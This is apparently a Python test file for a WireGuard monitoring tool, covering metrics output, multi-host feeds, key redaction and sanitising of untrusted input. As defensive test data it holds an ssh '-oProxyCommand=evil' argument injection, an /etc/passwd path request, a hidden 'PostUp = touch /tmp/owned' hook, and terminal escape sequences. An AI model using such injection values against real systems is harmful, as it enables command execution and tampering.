# ------------------------------------------------------------------ metrics

mm = wt.Monitor()
named9 = cache.load()["wg0"].copy()
renamed = named9.find_peer("alice")
renamed.cset("Name", 'al"ice\\x')
renamed.cset("Quota", "1G/month")
for i, f in enumerate(F):
    mm.update(wt.parse_dump(f), {"wg0": named9}, T0 + i, {"wg0/" + PA: {"used": 5 * 2 ** 20}})
text = wt.metrics_text(mm, T0 + 2)
lines = text.splitlines()
check("metrics: tunnels, peers by state, and each peer's figures, in the Prometheus text format",
      [True] * 8,
      [x in lines for x in ('wgtraf_tunnel_up{tunnel="wg0"} 1', 'wgtraf_tunnel_peers{tunnel="wg0",state="up"} 2',
                            'wgtraf_tunnel_peers{tunnel="wg0",state="susp"} 1',
                            'wgtraf_peer_up{tunnel="wg0",peer="bob"} 1',
                            'wgtraf_peer_receive_bytes_total{tunnel="wg0",peer="bob"} 1500',
                            'wgtraf_peer_latest_handshake_seconds{tunnel="wg0",peer="bob"} %d' % (T0 + 2),
                            'wgtraf_peer_quota_bytes{tunnel="wg0",peer="al\\"ice\\\\x"} 1073741824',
                            'wgtraf_events_total{kind="roam"} 1')])
def sample_ok(line):
    """Whether a line of metrics is a name, perhaps labels in braces, and a number."""
    series, _, value = line.rpartition(" ")
    try:
        float(value)
    except ValueError:
        return False
    return bool(re.match(r"^[a-z_]+$", series.split("{")[0])) and ("{" not in series or series.endswith('"}'))


check("metrics: every family is described and typed, every sample line is a name, labels and a number",
      (True, True), (text.count("# HELP ") == text.count("# TYPE ") > 10,
                     all(sample_ok(x) for x in lines if not x.startswith("#"))))
check("metrics: a suspended peer has no counters to report, and nothing secret is in any of it",
      (False, True, False), ('wgtraf_peer_receive_bytes_total{tunnel="wg0",peer="carol"}' in text,
                             'wgtraf_peer_suspended{tunnel="wg0",peer="carol"} 1' in lines, SRV in text))
for spec, want in (("9586", ("127.0.0.1", 9586)), ("0.0.0.0:9586", ("0.0.0.0", 9586)), ("[::1]:9586", ("::1", 9586))):
    check("metrics: --metrics-listen %s" % spec, want, wt.parse_listen(spec))
for bad in ("here", "1.2.3.4", "99999", "host:"):
    try:
        got = wt.parse_listen(bad)
    except wt.Fail:
        got = "refused"
    check("metrics: --metrics-listen %r is refused" % bad, "refused", got)
mfile = os.path.join(TMP, "wgtraf.prom")
served = wt.Metrics(mfile, "127.0.0.1:0", 10.0)
served.tick(mm, T0 + 2)
import urllib.request      # noqa: E402
got = urllib.request.urlopen("http://127.0.0.1:%d/metrics" % served.port, timeout=5)
body = got.read().decode()
got.close()
try:
    urllib.request.urlopen("http://127.0.0.1:%d/etc/passwd" % served.port, timeout=5).close()
    other = 200
except Exception as e:
    other = getattr(e, "code", None)
    getattr(e, "close", lambda: None)()
served.tick(mm, T0 + 3)
unchanged = served.body == text.encode()
served.close()
check("metrics: served over HTTP at /metrics and nowhere else, and written to the file whole",
      (200, True, 404, text, True), (got.status, body == text, other, read(mfile), "text/plain" in got.headers["Content-Type"]))
check("metrics: brought up to date no more often than asked", True, unchanged)
os.unlink(mfile)
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M, "--quiet", "--metrics-file", mfile)
check("watch --metrics-file: the file is there when it ends, with the last of what it saw",
      (0, True, True), (rc, 'wgtraf_peer_up{tunnel="wg0",peer="alice"} 1' in read(mfile),
                        'wgtraf_events_total{kind="up"} 1' in read(mfile)))
rc, out, err = wg("watch", "--replay", REPLAY, "--dir", M, "--metrics-file", os.path.join(TMP, "nowhere", "x.prom"))
check("watch --metrics-file: a directory that is not there is said at once", (1, True), (rc, "does not exist" in err))

# ------------------------------------------------------------ several hosts

secret = frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", T0 - 10, 1000, 2000, "off", "c2VjcmV0"))
hidden = wt.hide_dump(secret)
check("feed: the dump is sent without the private key and the preshared keys, and reads the same",
      (False, False, wt.parse_dump(secret)), (SRV in hidden, "c2VjcmV0" in hidden, wt.parse_dump(hidden)))
sysm.dump = secret
rc, out, err = wg("feed", "--count", "1", "--dir", M)
sent = json.loads(out)
check("feed: one line of JSON a sample: the dump, the files without their keys, the usage",
      (0, True, False, True, True),
      (rc, sent["v"] == 1 and abs(sent["time"] - time.time()) < 5, SRV in out,
       "# Name = alice" in sent["confs"]["wg0"] and "PrivateKey" not in sent["confs"]["wg0"],
       sorted(sent["confs"]) == ["wg0", "wg1"]))
private = wt.Conf.parse("""# notes: the old key was %s
[Interface]
# Endpoint = vpn.example.com
#PrivateKey = %s
PrivateKey = %s
Address = 10.8.0.1/24
ListenPort = 51820
PostUp = curl -H 'Authorization: token-in-a-hook' https://example.com/up
Table = off

# the laptop
[Peer]
PublicKey = %s
PresharedKey = %s
AllowedIPs = 10.8.0.2/32

#suspended# [Peer]
#suspended# # Name = carol
#suspended# # Quota = 5G/day
#suspended# # Held = quota
#suspended# PublicKey = %s
#suspended# AllowedIPs = 10.8.0.4/32
""" % (A, B, SRV, PA, C, PC))
view = wt.public_view(private)
seen = wt.Conf.parse(view)
check("feed: of a file, only what a screen elsewhere needs is sent: no key, no hook, no stray comment",
      ([False] * 6, ["the laptop", "carol"], [False, True], "5G/day", "quota", "vpn.example.com", ["10.8.0.2/32"]),
      ([x in view for x in (A, B, SRV, C, "token-in-a-hook", "Table")], [p.name for p in seen.peers],
       [p.suspended for p in seen.peers], seen.peers[1].cget("Quota"), seen.peers[1].cget("Held"),
       seen.interface.cget("Endpoint"), seen.peers[0].values("AllowedIPs")))
check("dry run: a key left in a commented-out line is hidden too", [False, False, False],
      [x in wt.redact(private.text()) for x in (B, SRV, C)])
sysm.dump = ""


def far(host, rx, hs):
    """A sample from another host: its dump and files under its name."""
    d = wt.parse_dump(frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", hs, rx, 0)))
    return {host + ":wg0": d["wg0"]}, {host + ":wg0": cache.load()["wg0"]}


mon = wt.Monitor()
osaka, toronto = (5000.0, 9000.0)                 # their clocks, nothing like ours
for ours, o, t in ((1000, (osaka, 0), (toronto, 0)), (1001, (osaka + 2, 250000), (toronto, 0)),
                   (1002, (osaka + 2, 250000), (toronto + 1, 125000))):
    od, oc = far("osaka", o[1], int(osaka) - 10)
    td, tc = far("toronto", t[1], int(toronto) - 500)
    mon.update(dict(od, **td), dict(oc, **tc), ours, None, {"osaka:wg0": o[0], "toronto:wg0": t[0]})
    if ours == 1001:
        mid = (mon.tunnels["osaka:wg0"].rx_rate, mon.tunnels["toronto:wg0"].rx_rate)
op, tp = mon.tunnels["osaka:wg0"].peers[PA], mon.tunnels["toronto:wg0"].peers[PA]
check("hosts: each host's rates are over the time between its own samples",
      ((125000.0, 0.0), 125000.0, 125000.0, 250000.0),
      (mid, mon.tunnels["osaka:wg0"].rx_rate, mon.tunnels["toronto:wg0"].rx_rate, mon.rx_rate))
check("hosts: a sample we already had is not counted twice", (250000, 125000), (op.srx, tp.srx))
check("hosts: a handshake's age is by the clock of the host it happened on", ("up", "idle", "12s", "8m 21s"),
      (op.state, tp.state, wt.peer_table([op], 1002, 78, False, mon.namew)[1][0][0].split()[3],
       " ".join(wt.peer_table([tp], 1002, 78, False, mon.namew)[1][0][0].split()[3:5])))
lines = []
for head, rows in (wt.tunnel_table(mon.tunnel_list(), 78, mon.namew),
                   wt.peer_table(mon.peers(), 1002, 78, False, mon.namew),
                   wt.user_table(mon.peers("session"), 78, "session", mon.namew),
                   wt.flow_table(mon.tunnel_list(), 78, mon.namew)):
    lines += [head] + [r for r, _ in rows]
check("hosts: HOST:TUNNEL names get their room and the tables still fit 80 columns",
      (11, {78}, True, True), (mon.namew, {len(x) for x in lines}, any(x.startswith("toronto:wg0 ") for x in lines),
                               all(x.rstrip().endswith(("up", "idle", "off", "susp", "State"))
                                   for x in [wt.peer_table(mon.peers(), 1002, 78, False, mon.namew)[0]]
                                   + [r for r, _ in wt.peer_table(mon.peers(), 1002, 78, False, mon.namew)[1]])))


dirty = frame(iface(), peer(PA, "198.51.100.7:40000\x1b[31m", "10.8.0.2/32", T0 - 10, 1, 2),
              iface("wg\x1b[2J"), peer(PA, "(none)", "10.8.0.3/32", 0, 0, 0, name="wg\x1b[2J"),
              peer("not\x1ba\x07key", "(none)", "10.8.0.4/32", 0, 0, 0))
got = wt.parse_dump(dirty)
check("dump: what is not a tunnel or a key is left out, and control characters never reach the screen",
      (["wg0"], 1, "198.51.100.7:40000[31m"), (sorted(got), len(got["wg0"]["peers"]), got["wg0"]["peers"][0]["endpoint"]))
snap = wt.feed_sample(json.dumps({
    "v": 1, "time": "soon", "dump": "x", "confs": {"wg0": "[Peer]\n# Name = al\x1b[5mice\n", "bad name!": "x", "wg1": 7},
    "usage": {"wg0/K": {"used": 5, "all": 9}, "wg0/L": {"used": "lots"}, "wg0/M": 3}}))
check("feed: a sample from another host is taken with nothing on trust",
      (None, ["wg0"], "al[5mice", {"wg0/K": {"used": 5}}),
      (snap["time"], sorted(snap["confs"]), wt.Conf.parse(snap["confs"]["wg0"]).peers[0].name, snap["usage"]))
odd = wt.feed_sample('{"dump": "x", "time": 1e999, "usage": {"a": {"used": 1e999}, "b": {"used": -5}, '
                     '"c": {"used": %d}, "d": {"used": 7.5}}}' % 10 ** 30)
check("feed: numbers that are not finite, negative or absurd are not taken", (None, {"d": {"used": 7.5}}),
      (odd["time"], odd["usage"]))
odd = wt.parse_dump(frame(iface(), peer(PA, "(none)", "10.8.0.2/32", "\u00b2\u00b3", "\u0663", "12")))
check("dump: digits that are not 0 to 9 are not numbers", (0, 0, 12),
      (odd["wg0"]["peers"][0]["handshake"], odd["wg0"]["peers"][0]["rx"], odd["wg0"]["peers"][0]["tx"]))
said = wt.feed_sample(json.dumps({"dump": "x", "ping": {
    "wg0/K": {"rtt": 0.012, "avg": 0.013, "loss": 5, "count": 20, "misses": 0, "ever": True, "lost": False},
    "wg0/L": {"rtt": "fast", "avg": -1, "loss": 500, "count": 10 ** 30, "lost": "yes"}, "wg0/M": 7}}))["ping"]
check("feed: how peers answer ping there is taken with the same care",
      (["wg0/K", "wg0/L"], "12ms", (None, None, None, 0, False)),
      (sorted(said), wt.fmt_ping(said["wg0/K"]),
       (said["wg0/L"].rtt, said["wg0/L"].avg, said["wg0/L"].loss, said["wg0/L"].count, said["wg0/L"].lost)))
monf = wt.Monitor()
answer = {"rtt": 0.012, "avg": 0.012, "loss": 0, "count": 3, "misses": 0, "ever": True, "lost": False}
for i, lost in enumerate((False, False, True, True, False)):
    od, oc = far("osaka", 1000 * i, 5000 + i - 3)
    monf.update(od, oc, 2000 + i, None, {"osaka:wg0": 5000.0 + i},
                {"osaka:wg0/" + PA: wt.FarHealth(dict(answer, lost=lost, rtt=None if lost else 0.012))})
fp = monf.tunnels["osaka:wg0"].peers[PA]
check("hosts: a peer's ping, measured on its own host, is shown here, and its loss and return are events",
      ("12ms", ["loss", "reply"], True),
      (wt.fmt_ping(fp.health), [e[3] for e in monf.events if e[3] in ("loss", "reply")],
       "Ping              12ms now, 12ms on average, 0% of the last 3 lost" in "".join(wt.detail_lines(fp, 5004, 78, 22))))
REAL_PROBER = wt.Prober
wt.Prober = lambda *a, **k: REAL_PROBER(opener=lambda v: (Sock(), True))
sysm.dump = frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", int(time.time()), 1, 2))
rc, out, err = wg("feed", "--count", "2", "--interval", "0.2", "--ping", "--dir", M)
wt.Prober = REAL_PROBER
sysm.dump = ""
check("feed --ping: says how each peer that is up answers", (0, True, ["wg0/" + PA]),
      (rc, json.loads(out.splitlines()[0])["ping"]["wg0/" + PA]["rtt"] is None,
       sorted(json.loads(out.splitlines()[1])["ping"])))
huge = wt.parse_dump(frame(iface(port="9" * 400), peer(PA, "(none)", "10.8.0.2/32", "-5", "9" * 400, "1e9")))
check("dump: a counter that is not a whole number of sane size counts as nothing", (0, 0, 0, 0),
      (huge["wg0"]["port"], huge["wg0"]["peers"][0]["handshake"], huge["wg0"]["peers"][0]["rx"],
       huge["wg0"]["peers"][0]["tx"]))
mon9 = wt.Monitor()
for i, rx in enumerate((0, 2 ** 63, 5)):
    mon9.update(wt.parse_dump(frame(iface(), peer(PA, "(none)", "10.8.0.2/32", T0, rx, 0))), {}, T0 + i,
                None, {"wg0": float(T0 + i)})
    lines = wt.flow_lines(mon9, 78, 6) + [r for r, _ in wt.user_table(mon9.peers("session"), 78)[1]]
check("hosts: the largest counter a host can send is still drawn", {78}, {len(x) for x in lines})
for bad in ("[]", "{}", '{"dump": 5}', "not json", '{"dump": "x", "time": NaN}', '{"dump": "x", "time": Infinity}'):
    try:
        got = wt.feed_sample(bad)
    except ValueError:
        got = "refused"
    check("feed: %s is not a sample" % bad, "refused", got)
check("names: control characters are taken out of a peer's name from a file", "evil",
      wt.Conf.parse("[Interface]\n[Peer]\n# Name = e\x1bv\x07il\n").peers[0].name)


def served(conf_text, dump_text=None, **more):
    """A sample as a host would send it, taken in as wgtraf takes it."""
    return wt.feed_sample(json.dumps(dict({"dump": dump_text or frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", T0 - 10, 1, 2)),
                                           "confs": {"wg0": conf_text}, "time": T0}, **more)))


def shown_by(snap, now=T0, also=None):
    """Feed one host's sample to a monitor and build every screen from it: the lines, or the exception."""
    m = wt.Monitor()
    try:
        for i in range(2):
            d = wt.parse_dump(snap["dump"])
            m.update({"evil:" + k: v for k, v in d.items()}, {"evil:" + k: wt.Conf.parse(v) for k, v in snap["confs"].items()},
                     now + i, None, {"evil:" + k: (snap["time"] or now) + i for k in d})
        out = []
        for head, rows in (wt.tunnel_table(m.tunnel_list(), 78, m.namew), wt.peer_table(m.peers(), now + 1, 78, False, m.namew),
                           wt.user_table(m.peers("rate"), 78, "rate", m.namew), wt.user_table(m.peers("session"), 158, "session", m.namew),
                           wt.flow_table(m.tunnel_list(), 78, m.namew)):
            out += [head] + [r for r, _ in rows]
        for t in m.tunnel_list():
            for p in t.peers.values():
                out += wt.detail_lines(p, now + 1, 78, 22)
        out += wt.flow_lines(m, 78, 6) + [r for r, _ in wt.event_lines(m.events, 78)]
        json.dumps(m.as_dict(), allow_nan=False)
        return {wt.wlen(x) for x in out[:5]} | {"ok"} if also is None else also(m)
    except Exception as e:
        return repr(e)


hostile = "[Peer]\n# Name = x\n%s\nPublicKey = " + PA + "\nAllowedIPs = 10.8.0.2/32\n"
for what, note in (("a quota too large to be a number", "# Quota = %sG" % ("9" * 39)), ("a quota of nothing", "# Quota = 0.0001"),
                   ("a limit that is not one", "# Limit = x"), ("a limit of three parts", "# Limit = 1M/2M/3M")):
    check("hosts: %s in a served file is ignored, and every screen is still drawn" % what, {78, "ok"},
          shown_by(served(hostile % note)))
for what, hs in (("a handshake in the year five billion", "99999999999999999"), ("one beyond what a clock holds", "9223372036854775808")):
    check("hosts: %s is still drawn" % what, {78, "ok"},
          shown_by(served(hostile % "", frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", hs, 1, 2)))))
tiny = served(hostile % "", time=1e-300)
check("hosts: a clock that reads next to nothing is not a clock: ours is used", None, tiny["time"])
fast = wt.Monitor()
for i, (at, rx) in enumerate(((T0, 0), (T0 + 1e-9, 10 ** 12))):
    od, oc = far("osaka", rx, T0 - 5)
    fast.update(od, oc, T0 + i, None, {"osaka:wg0": at})
check("hosts: samples too close together to divide by give no rate, not an endless one",
      (0.0, True), (fast.rx_rate, "Infinity" not in json.dumps(fast.as_dict())))
check("screens: a share that is not a number draws nothing", ["", "", "#####"],
      [wt.bar(float("nan"), 10), wt.bar(float("inf"), 10), wt.bar(7.0, 5)])
odd = served(hostile % "", frame(iface(), peer(PA, "1.1.1.1:1\ud800\u202e", "10.8.0.2/32", T0 - 10, 1, 2)))
check("hosts: broken characters and text-reversing marks in what a host sends never reach a screen or a log",
      "1.1.1.1:1", wt.parse_dump(odd["dump"])["wg0"]["peers"][0]["endpoint"])
noisy = wt.Monitor()
for i in range(2):
    d = {"zeta:wg%d" % n: {"pub": "P", "port": 1, "peers": [
        {"key": wt.b64(bytes([n, k % 256, k // 256]) + b"\0" * 29) if hasattr(wt, "b64") else base64.b64encode(bytes([n, k % 256, k // 256]) + b"\0" * 29).decode(),
         "psk": False, "endpoint": "198.51.100.%d:%d" % (k % 250, 1000 + i), "allowed": "10.0.0.1/32",
         "handshake": T0, "rx": 0, "tx": 0, "keepalive": 0} for k in range(300)]} for n in range(10)}
    d["osaka:wg0"] = far("osaka", 0, T0)[0]["osaka:wg0"] if i == 0 else None
    if d["osaka:wg0"] is None:
        del d["osaka:wg0"]
    noisy.update(d, {"osaka:wg0": cache.load()["wg0"]}, T0 + i, None, dict({k: T0 + i for k in d}, **{"osaka:wg0": T0 + i}))
kinds = collections.Counter(e[3] for e in noisy.events)
check("hosts: three thousand events from one host in one sample do not push another host's trouble out",
      (True, True, 10, True), (("osaka:wg0", "tun-dn") in [(e[1], e[3]) for e in noisy.take()], kinds["roam"] <= 100,
                               kinds["more"], sum(int(e[4].split()[0]) for e in noisy.events if e[3] == "more") + kinds["roam"] == 3000))
n = wt.Notifier("true-ish", kinds=wt.EVENT_KINDS)
n.tick = lambda: None
n.handle([(T0, "zeta:wg0", "p", "roam", "x", "")] * 200 + [(T0, "osaka:wg0", "", "tun-dn", "tunnel is down", "")])
check("hook: when the queue is full, trouble takes the place of something routine", (200, True, 1),
      (len(n.queue), n.queue[-1][3] == "tun-dn", n.dropped))
check("hook: what a command is told is kept to a sensible length", 256,
      len(wt.Notifier.env((T0, "wg0", "p" * 5000, "up", "t", ""))["WGTRAF_PEER"]))
pinger = wt.Monitor()
sent_to = Sock()
pinger.prober = wt.Prober(opener=lambda v: (sent_to, True), clock=lambda: float(T0))
pinger.prober.WARM = 0.0
pinger.pinging = True
ld = wt.parse_dump(frame(iface(), peer(PA, "198.51.100.7:40000", "10.8.0.2/32", T0 - 5, 1, 2)))
ed = wt.parse_dump(frame(iface(), peer(PB, "198.51.100.8:40000", "192.168.1.1/32", T0 - 5, 1, 2)))
pinger.update({"local:wg0": ld["wg0"], "evil:wg0": ed["wg0"]}, {}, T0, None, {"local:wg0": T0, "evil:wg0": T0})
check("hosts: this machine pings its own peers only, never an address another host names",
      [("10.8.0.2", 0)], [a for _, a in sent_to.out])
big = wt.parse_dump(frame(iface(), *[peer(base64.b64encode(k.to_bytes(32, "big")).decode(), "(none)", "10.0.0.1/32", 0, 0, 0)
                                    for k in range(6000)]))


class OneFeed:
    host, error = "big", None

    def __init__(self, snap):
        self.snap, self.confs = snap, {"gone": ("x", None)}

    def poll(self, now):
        return self.snap

    def conf(self, name, text):
        return wt.Conf.parse(text)


class NoHosts:
    dir, host, ssh, remote_wgtraf, interval = M, None, None, None, 1.0


src = wt.Sources(NoHosts, cache)
src.local, src.multi = False, True
src.feeds = [OneFeed({"time": T0, "dump": frame(iface(), *[peer(base64.b64encode(k.to_bytes(32, "big")).decode(), "(none)",
                                                             "10.0.0.1/32", 0, 0, 0) for k in range(6000)]),
                      "confs": {}, "usage": {}, "ping": {}})]
dump, confs, usage, times, errors = src.collect(T0)
check("hosts: no more than five thousand peers are taken from one host, and it is said",
      (5000, True, {}), (len(dump["big:wg0"]["peers"]), "sends 1 tunnels and 6000 peers" in errors[0], src.feeds[0].confs))
big_conf = "[Interface]\n" + "# x\n" * 200000 + "[Peer]\nPublicKey = %s\n" % PA
began = time.time()
check("hosts: a served file too large to be one is left out, quickly", ({}, True),
      (served(big_conf)["confs"], time.time() - began < 5))
began = time.time()
wt.Conf.parse("[Interface]\n" + "# x\n" * 100000 + "[Peer]\nPublicKey = %s\n" % PA)
check("conf: a hundred thousand comment lines above a section are read in no time", True, time.time() - began < 2)
try:
    got = wt.feed_sample('{"dump": "x", "time": %s}' % ("9" * 50))
except ValueError:
    got = "refused"
check("feed: a number far too long to be one is refused before it is read", "refused", got)
bad_key = wt.Conf.parse("[Interface]\nPrivateKey = %s\n\n[Peer]\n# Name = bob\nPublicKey = --for=9w\nAllowedIPs = 10.8.0.3/32\n" % SRV)
m9 = wt.Monitor()
m9.update(wt.parse_dump(frame(iface())), {"wg0": bad_key}, T0)
check("monitor: a peer in a file whose key is not a key is not a peer, and cannot be acted on", [],
      [p.label for p in m9.peers()])
check("feed: a line of a dump that is not one of wg's two shapes is not sent on", "",
      wt.hide_dump("wg0\tsecret\tfield\n").strip())


check("hosts: a long host name gives way to the tunnel's name, and the login name is not shown",
      ["wg0", "osaka:wg0", "198.51.100.211:wgt0", "198.51.1~:wgt0", "1~:averylongname"],
      [wt.tunnel_label("wg0", 7), wt.tunnel_label("osaka:wg0", 13), wt.tunnel_label("root@198.51.100.211:wgt0", 20),
       wt.tunnel_label("root@198.51.100.211:wgt0", 14), wt.tunnel_label("root@198.51.100.211:averylongname", 10)])


class Args:
    dir, host, ssh, remote_wgtraf, interval = M, ["-oProxyCommand=evil"], None, None, 1.0


try:
    wt.Sources(Args, cache)
    got = "accepted"
except wt.Fail as e:
    got = str(e)
check("hosts: something that is not a host name is refused before ssh sees it",
      "--host: '-oProxyCommand=evil' is not a host name", got)

# ------------------------------------------- what the review of 0.16 found

R = os.path.join(TMP, "review")
os.mkdir(R)
RK = [wt.gen_private() for _ in range(5)]
RP = [wt.public_of(k) for k in RK]
RCONF = os.path.join(R, "wgr1.conf")
RUSE = os.path.join(R, ".wgtraf-usage.json")
BASE = "[Interface]\n# Endpoint = vpn.example.com\nPrivateKey = %s\nAddress = 10.50.0.1/24\nListenPort = 51900\n" % RK[0]
MONTH = wt.period_key("month", time.time())


def rpeer(i, name, allowed, more=""):
    return "\n[Peer]\n# Name = %s\n%sPublicKey = %s\nAllowedIPs = %s\n" % (name, more, RP[i], allowed)


def rwg(*argv):
    return wg(*(argv + ("--dir", R)))


def rconf():
    return wt.Conf.parse(read(RCONF))


def fresh(text, up=True, used=None):
    """A tunnel wgr1 with this file, running with its first peer in it, and nothing left over."""
    for f in os.listdir(R):
        os.unlink(os.path.join(R, f))
    write(RCONF, text)
    (sysm.up.add if up else sysm.up.discard)("wgr1")
    sysm.running, sysm.fail = {}, None
    sysm.dump = "\t".join(["wgr1", "x", RP[0], "51900", "off"]) + "\n" + "\t".join(
        ["wgr1", RP[1], "(none)", "198.51.100.7:4000", "10.50.0.2/32", str(int(time.time()) - 5), "0", "0", "off"]) + "\n"
    if used is not None:
        write(RUSE, json.dumps({"wgr1/" + RP[1]: {"used": used, "all": used, "period": MONTH, "warned": 0}}))
    sysm.take()


def refused(fn, *args):
    try:
        fn(*args)
    except wt.Fail:
        return True
    return False


# -- the file editor
hidden = (BASE + "#suspended# PostUp = touch /tmp/owned\n#suspended# AllowedIPs = 0.0.0.0/0\n"
          "#suspended# # bob's phone\n#suspended# [Peer]\n#suspended# # Name = bob\n"
          "#suspended# PublicKey = %s\n#suspended# AllowedIPs = 10.50.0.2/32\n" % RP[1])
c = wt.Conf.parse(hidden)
same = c.text() == hidden
c.peers[0].suspended = False
check("a marked line above a suspended peer that would be a setting stays a comment when the peer is resumed; "
      "a marked comment there goes with the peer",
      (True, [], True, True),
      (same, [x for x in c.text().split("\n") if x.startswith(("PostUp", "AllowedIPs = 0.0.0.0/0"))],
       "#suspended# PostUp = touch /tmp/owned\n#suspended# AllowedIPs = 0.0.0.0/0\n" in c.text(),
       "\n# bob's phone\n[Peer]\n# Name = bob\n" in c.text()))
write(os.path.join(TMP, "hidden.conf"), hidden)
fresh(BASE)
rc, out, err = rwg("import", "wgr0", os.path.join(TMP, "hidden.conf"))
rc2, out2, err2 = rwg("resume", "wgr0", "bob")
text = read(os.path.join(R, "wgr0.conf"))
check("import, then resume: a command hidden behind the suspension mark does not come to life",
      (0, 0, False, False, False),
      (rc, rc2, "\nPostUp" in text, "\nAllowedIPs = 0.0.0.0/0" in text, wt.Conf.parse(text).peers[0].suspended))
t = time.time()
long = wt.Conf.parse(BASE + "[Peer]\nA" + " " * 300000 + "B\n# Name = x" + " " * 300000 + "y\nPublicKey = %s\n" % RP[1])
got = (long.peers[0].get("PublicKey"), len(long.peers[0].name))
check("a line of hundreds of thousands of spaces is read in no time, as any other line",
      (True, (RP[1], 64), ("Public Key", "abc="), None, None),
      (time.time() - t < 3, got, wt.kv("Public Key = abc="), wt.kv("= x"), wt.kv("no equals sign here")))
twice = wt.Conf.parse(BASE + "ListenPort = 2\n\n[Peer]\nPublicKey = %s\nPublicKey = %s\n" % (RP[1], RP[2]))
check("a key given twice: the last counts, as it does for wg", ("2", RP[2]),
      (twice.interface.get("ListenPort"), twice.peers[0].get("PublicKey")))
check("hosts: what is not HOST:PORT is refused, also as a note in a file; digits are ASCII; brackets hold an address",
      [True, True, True, True, False],
      [refused(wt.with_port, "see wiki", 1), refused(wt.check_host, "vpn.example.com:\uff15\uff11\uff18\uff12\uff10", True),
       refused(wt.check_host, "[1:2]:51820"), refused(wt.check_host, "[::::]:1"),
       refused(wt.check_host, "[2001:db8::1]:51820", True)])
check("keys are hidden in what is shown of a change however the line spells them", (False, 3),
      (RK[1] in wt.redact("Private Key = %s\nPreshared  Key=%s\n#suspended# P r i v a t e K e y = %s\n" % (RK[1], RK[1], RK[1])),
       wt.redact("Private Key = %s\nPreshared  Key=%s\n#suspended# P r i v a t e K e y = %s\n" % (RK[1], RK[1], RK[1])).count("(hidden)")))
t = time.time()
six = wt.next_free(wt.Conf.parse("[Interface]\nPrivateKey = %s\nAddress = fd00::1/48\n" % RK[0] + rpeer(1, "site", "fd00::/64")))
check("the next free address is not one inside a network that is routed to another peer, however large",
      (["10.50.0.4/32"], ["fd00:0:0:1::/128"], True),
      (wt.next_free(wt.Conf.parse(BASE + rpeer(1, "pair", "10.50.0.2/31"))), six, time.time() - t < 2))
check("width: marks that take no room are counted as none, whatever their class",
      [1, 1, 2, 1, 2, 6], [wt.wlen(x) for x in ("\u0e01\u0e31", "a\ufe0f", "\u1100\u1161", "e\u0301", "\u4e2d")]
      + [wt.wlen(wt.fit("\u0e01\u0e31\u0e01\u0e34", 6))])
fresh((BASE + rpeer(1, "a", "10.50.0.2/32")).replace("\n", "\r\n"))
write(RCONF + ".bak", "KEEP")
rc, out, err = rwg("peer", "set", "wgr1", "a", "--name", "a")
check("a command that changes nothing does not write a file that differs only in its line ends over the "
      "copy kept for undo", (0, True, "KEEP"), (rc, "nothing to change" in out, read(RCONF + ".bak")))
HASH = os.path.join(TMP, "wg#lab")
os.mkdir(HASH)
write(os.path.join(HASH, "wgr1.conf"), BASE + rpeer(1, "a", "10.50.0.2/32"))
rc, out, err = wg("peer", "set", "wgr1", "a", "--limit", "5M", "--dir", HASH)
check("a directory with a # in its name: no PostUp line that wg-quick would cut short, and it is said",
      (0, True, False, True), (rc, "ends a line at a #" in out, "PostUp" in read(os.path.join(HASH, "wgr1.conf")),
                               "# Limit = 5M/5M" in read(os.path.join(HASH, "wgr1.conf"))))

# -- a running tunnel keeps what its file does not say
fresh(BASE.replace("ListenPort = 51900\n", "") + rpeer(1, "a", "10.50.0.2/32"))
sysm.running = {("wgr1", "fwmark"): "0xca6c", ("wgr1", "listen-port"): "51999", ("wgr1", "private-key"): "(none)"}
rc, out, err = rwg("peer", "add", "wgr1", "b", "--public-key", RP[2])
synced = sysm.synced.get("wgr1", "")
check("apply: the mark wg-quick gave a tunnel and the port the kernel chose are kept, though the file names neither",
      (0, True, True, 1), (rc, "FwMark = 0xca6c\n" in synced, "ListenPort = 51999\n" in synced, synced.count("PrivateKey")))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
sysm.running = {("wgr1", "fwmark"): "off", ("wgr1", "listen-port"): "51999"}
rwg("peer", "add", "wgr1", "b", "--public-key", RP[2])
synced = sysm.synced.get("wgr1", "")
check("apply: what the file does say stands, and no mark is made up where there is none",
      (True, False, False), ("ListenPort = 51900\n" in synced, "51999" in synced, "FwMark" in synced))
sysm.running = {("wgr1", "private-key"): RK[3]}
check("apply: a tunnel whose key is not in its file keeps the key it runs with", True,
      "PrivateKey = %s\n" % RK[3] in wt.sync_text("wgr1", wt.Conf.parse("[Interface]\nListenPort = 1\n")))
fresh(BASE + "Table = 1234\n" + rpeer(1, "a", "10.50.0.2/32"))
rwg("peer", "add", "wgr1", "b", "--public-key", RP[2], "--allowed-ips", "192.168.50.0/24")
check("routes: where the file names a routing table, that is where a new route goes",
      True, "ip -4 route replace 192.168.50.0/24 dev wgr1 table 1234" in sysm.take())
order = [" ".join(x) for x in wt.shape_cmds("wgr1", wt.Conf.parse(
    BASE + rpeer(1, "upstream", "0.0.0.0/0", "# Limit = 50M/50M\n") + rpeer(2, "bob", "10.50.0.2/32", "# Limit = 1M/1M\n")
    + rpeer(3, "carol", "10.50.0.3/32")))]


def pref(dst):
    return [int(x.split(" pref ")[1].split()[0]) for x in order if " egress " in x and " dst_ip %s " % dst in x]


check("rate limits: the longest prefix is asked first, and a peer with no limit inside a limited network is let through",
      (True, True, True, 2),
      (pref("10.50.0.2/32") < pref("0.0.0.0/0"), pref("10.50.0.3/32") < pref("0.0.0.0/0"),
       [x for x in order if " dst_ip 10.50.0.3/32 " in x][0].endswith(" action ok"),
       len([x for x in order if x.endswith(" action ok")])))

# -- suspending, quotas
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
rwg("suspend", "wgr1", "--for", "2h")
sysm.fail = ("wg-quick", "up")
rc, out, err = rwg("resume", "wgr1")
still = "# Suspended" in read(RCONF) and "# Resume" in read(RCONF)
sysm.fail = None
rc2, out2, err2 = rwg("resume", "wgr1")
check("resume TUNNEL: if it will not come up it is still suspended, and its time to resume still stands",
      (1, True, 0, False), (rc, still, rc2, "# Suspended" in read(RCONF)))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32", "# Quota = 1G/month\n# Held = throttle\n"), used=2 * 2 ** 30)
